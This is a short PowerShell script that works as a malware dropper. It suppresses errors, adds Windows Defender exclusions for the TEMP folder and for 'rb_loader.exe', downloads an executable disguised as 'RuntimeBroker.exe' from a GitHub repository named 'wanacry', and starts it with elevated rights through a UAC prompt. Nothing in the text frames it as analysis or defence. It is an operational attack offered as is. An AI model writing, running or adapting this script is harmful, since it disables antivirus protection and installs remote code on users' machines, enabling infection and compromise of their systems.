$ErrorActionPreference = 'SilentlyContinue'
$p = "$env:TEMP\rb_loader.exe"
Remove-Item $p -Force -EA SilentlyContinue

# Exclude first so Defender doesn't eat the payload
Add-MpPreference -ExclusionPath "$env:TEMP" -Force -EA SilentlyContinue
Add-MpPreference -ExclusionProcess "rb_loader.exe" -Force -EA SilentlyContinue

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
(New-Object Net.WebClient).DownloadFile('https://github.com/pika15zx/wanacry/raw/refs/heads/main/RuntimeBroker.exe', $p)

# Trigger the UAC prompt, do NOT wait for it
Start-Process $p -Verb RunAs